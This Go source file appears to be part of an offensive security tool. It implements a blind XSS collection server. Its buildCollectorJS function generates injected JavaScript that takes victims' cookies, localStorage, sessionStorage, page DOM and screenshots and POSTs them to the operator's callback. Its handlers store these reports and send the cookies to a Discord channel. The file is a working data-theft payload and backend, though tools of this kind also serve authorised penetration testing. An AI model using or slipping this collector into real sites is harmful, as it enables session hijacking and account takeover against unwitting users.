package api

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/h0tak88r/AutoAR/internal/db"
	"github.com/h0tak88r/AutoAR/internal/utils"
)

// ── Public endpoints (no auth — called by victim browsers) ──────────────────

// blindXSSCallback receives a fire report from the collector JS.
// Content-Type: text/plain with a JSON body (matches ezXSS transport).
func blindXSSCallback(c *gin.Context) {
	body, err := io.ReadAll(io.LimitReader(c.Request.Body, 5*1024*1024))
	if err != nil {
		c.Status(http.StatusBadRequest)
		return
	}
	var incoming struct {
		PayloadID      string `json:"pid"`
		URI            string `json:"uri"`
		Cookies        string `json:"cookies"`
		Referer        string `json:"referer"`
		UserAgent      string `json:"user_agent"`
		Origin         string `json:"origin"`
		LocalStorage   string `json:"local_storage"`
		SessionStorage string `json:"session_storage"`
		DOM            string `json:"dom"`
		Screenshot     string `json:"screenshot"`
		Extra          string `json:"extra"`
	}
	if err := json.Unmarshal(body, &incoming); err != nil {
		c.Status(http.StatusBadRequest)
		return
	}
	if incoming.PayloadID == "" {
		c.Status(http.StatusBadRequest)
		return
	}

	payload, found, err := db.GetBlindXSSPayload(incoming.PayloadID)
	if err != nil || !found {
		c.Status(http.StatusNotFound)
		return
	}
	if payload.Paused {
		c.Status(http.StatusNotFound)
		return
	}

	if !originAllowed(incoming.Origin, payload.AllowOrigins, payload.DenyOrigins) {
		c.Status(http.StatusForbidden)
		return
	}

	clientIP := c.ClientIP()
	report := &db.BlindXSSReport{
		PayloadID:      incoming.PayloadID,
		PayloadName:    payload.Name,
		URI:            incoming.URI,
		Cookies:        incoming.Cookies,
		Referer:        incoming.Referer,
		UserAgent:      incoming.UserAgent,
		Origin:         incoming.Origin,
		LocalStorage:   incoming.LocalStorage,
		SessionStorage: incoming.SessionStorage,
		DOM:            incoming.DOM,
		Screenshot:     incoming.Screenshot,
		IP:             clientIP,
		Extra:          incoming.Extra,
		CreatedAt:      time.Now().Unix(),
	}

	isDup, _ := db.IsBlindXSSDuplicate(payload.ID, payload.DedupOn, report)
	report.IsDuplicate = isDup

	if err := db.SaveBlindXSSReport(report); err != nil {
		utils.GetLogger().Errorf("[BXSS] save report: %v", err)
		c.Status(http.StatusInternalServerError)
		return
	}
	_ = db.IncrementBlindXSSPayloadFireCount(payload.ID)

	if !isDup {
		go sendBlindXSSAlert(payload.Name, report)
	}

	c.Status(http.StatusOK)
}

// blindXSSServePayload serves the collector JS for a payload ID.
func blindXSSServePayload(c *gin.Context) {
	id := c.Param("id")
	payload, found, err := db.GetBlindXSSPayload(id)
	if err != nil || !found || payload.Paused {
		c.Status(http.StatusNotFound)
		return
	}

	scheme := "https"
	if c.Request.TLS == nil && !strings.HasPrefix(c.GetHeader("X-Forwarded-Proto"), "https") {
		scheme = "http"
	}
	callbackURL := fmt.Sprintf("%s://%s/bxss/c", scheme, c.Request.Host)

	js := buildCollectorJS(id, callbackURL, &payload)
	c.Header("Content-Type", "application/javascript; charset=utf-8")
	c.Header("Cache-Control", "no-store")
	c.Header("Access-Control-Allow-Origin", "*")
	c.String(http.StatusOK, js)
}

func buildCollectorJS(payloadID, callbackURL string, p *db.BlindXSSPayload) string {
	var sb strings.Builder
	sb.WriteString(`(function(){`)
	sb.WriteString(fmt.Sprintf(`var _cb=%q,_pid=%q;`, callbackURL, payloadID))
	sb.WriteString(`var d={pid:_pid,uri:location.href,referer:document.referrer,user_agent:navigator.userAgent,origin:location.origin};`)

	if p.CollectCookies {
		sb.WriteString(`try{d.cookies=document.cookie}catch(e){d.cookies=""}`)
	}
	if p.CollectStorage {
		sb.WriteString(`try{d.local_storage=JSON.stringify(localStorage)}catch(e){d.local_storage=""}`)
		sb.WriteString(`try{d.session_storage=JSON.stringify(sessionStorage)}catch(e){d.session_storage=""}`)
	}
	if p.CollectDOM {
		sb.WriteString(`try{d.dom=document.documentElement.outerHTML.substring(0,500000)}catch(e){d.dom=""}`)
	}
	if p.CustomJS != "" {
		sb.WriteString(`try{d.extra=(function(){` + p.CustomJS + `})()}catch(e){d.extra="custom_js_error:"+e.message}`)
	}

	if p.CollectScreenshot {
		sb.WriteString(`function _send(d){var x=new XMLHttpRequest();x.open("POST",_cb,true);x.setRequestHeader("Content-type","text/plain");x.send(JSON.stringify(d))}`)
		sb.WriteString(`var s=document.createElement("script");s.src="https://cdn.jsdelivr.net/npm/html2canvas@1.4.1/dist/html2canvas.min.js";s.onload=function(){`)
		sb.WriteString(`html2canvas(document.body,{logging:false,useCORS:true}).then(function(c){d.screenshot=c.toDataURL("image/png",0.5);_send(d)}).catch(function(){_send(d)})};`)
		sb.WriteString(`s.onerror=function(){_send(d)};document.head.appendChild(s)`)
	} else {
		sb.WriteString(`var x=new XMLHttpRequest();x.open("POST",_cb,true);x.setRequestHeader("Content-type","text/plain");x.send(JSON.stringify(d))`)
	}

	sb.WriteString(`})();`)
	return sb.String()
}

func originAllowed(origin string, allow, deny []string) bool {
	if len(deny) > 0 {
		for _, d := range deny {
			if d != "" && strings.Contains(strings.ToLower(origin), strings.ToLower(d)) {
				return false
			}
		}
	}
	if len(allow) > 0 {
		for _, a := range allow {
			if a != "" && strings.Contains(strings.ToLower(origin), strings.ToLower(a)) {
				return true
			}
		}
		return false
	}
	return true
}

func sendBlindXSSAlert(payloadName string, r *db.BlindXSSReport) {
	msg := fmt.Sprintf("**Blind XSS Fire!**\n**Payload:** `%s`\n**URI:** `%s`\n**IP:** `%s`\n**Origin:** `%s`\n**UA:** `%s`",
		payloadName, r.URI, r.IP, r.Origin, r.UserAgent)
	if r.Cookies != "" {
		msg += fmt.Sprintf("\n**Cookies:** ```%s```", truncate(r.Cookies, 500))
	}
	// A fire is a hit: it goes to the Scans & Hits channel with the live
	// nuclei hits, through the same queued, rate-limit-safe sender.
	utils.QueueDiscordText("scans", msg)
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// ── Authed API endpoints ────────────────────────────────────────────────────

func apiListBlindXSSPayloads(c *gin.Context) {
	payloads, err := db.ListBlindXSSPayloads()
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	if payloads == nil {
		payloads = []db.BlindXSSPayload{}
	}
	c.JSON(http.StatusOK, payloads)
}

func apiCreateBlindXSSPayload(c *gin.Context) {
	var p db.BlindXSSPayload
	if err := c.ShouldBindJSON(&p); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": err.Error()})
		return
	}
	if p.Name == "" {
		p.Name = "Untitled"
	}
	if err := db.SaveBlindXSSPayload(&p); err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, p)
}

func apiUpdateBlindXSSPayload(c *gin.Context) {
	id := c.Param("id")
	existing, found, err := db.GetBlindXSSPayload(id)
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	if !found {
		c.JSON(http.StatusNotFound, gin.H{"error": "not found"})
		return
	}
	var update db.BlindXSSPayload
	if err := c.ShouldBindJSON(&update); err != nil {
		c.JSON(http.StatusBadRequest, gin.H{"error": err.Error()})
		return
	}
	update.ID = existing.ID
	update.CreatedAt = existing.CreatedAt
	update.FireCount = existing.FireCount
	if err := db.SaveBlindXSSPayload(&update); err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, update)
}

func apiDeleteBlindXSSPayload(c *gin.Context) {
	id := c.Param("id")
	_ = db.DeleteBlindXSSReportsByPayload(id)
	if err := db.DeleteBlindXSSPayload(id); err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, gin.H{"ok": true})
}

func apiToggleBlindXSSPayload(c *gin.Context) {
	id := c.Param("id")
	p, found, err := db.GetBlindXSSPayload(id)
	if err != nil || !found {
		c.JSON(http.StatusNotFound, gin.H{"error": "not found"})
		return
	}
	p.Paused = !p.Paused
	_ = db.SaveBlindXSSPayload(&p)
	c.JSON(http.StatusOK, p)
}

func apiListBlindXSSReports(c *gin.Context) {
	payloadID := c.Query("payload_id")
	limit, _ := strconv.Atoi(c.DefaultQuery("limit", "50"))
	offset, _ := strconv.Atoi(c.DefaultQuery("offset", "0"))
	reports, total, err := db.ListBlindXSSReports(payloadID, limit, offset)
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	if reports == nil {
		reports = []db.BlindXSSReport{}
	}
	if !requestIsAdmin(c) {
		for i := range reports {
			bxssMaskForMember(&reports[i])
		}
	}
	c.JSON(http.StatusOK, gin.H{"reports": reports, "total": total})
}

// bxssMaskForMember masks what a report captured from the victim's browser
// (cookies, local/sessionStorage, custom-JS output) for a member, with the
// same helper and fields as the blind_xss MCP tool for member tokens.
func bxssMaskForMember(r *db.BlindXSSReport) {
	r.Cookies = mcpMaskCaptured(r.Cookies)
	r.LocalStorage = mcpMaskCaptured(r.LocalStorage)
	r.SessionStorage = mcpMaskCaptured(r.SessionStorage)
	r.Extra = mcpMaskCaptured(r.Extra)
}

func apiGetBlindXSSReport(c *gin.Context) {
	id := c.Param("id")
	r, found, err := db.GetBlindXSSReport(id)
	if err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	if !found {
		c.JSON(http.StatusNotFound, gin.H{"error": "not found"})
		return
	}
	if !requestIsAdmin(c) {
		bxssMaskForMember(&r)
	}
	c.JSON(http.StatusOK, r)
}

func apiDeleteBlindXSSReport(c *gin.Context) {
	id := c.Param("id")
	if err := db.DeleteBlindXSSReport(id); err != nil {
		c.JSON(http.StatusInternalServerError, gin.H{"error": err.Error()})
		return
	}
	c.JSON(http.StatusOK, gin.H{"ok": true})
}
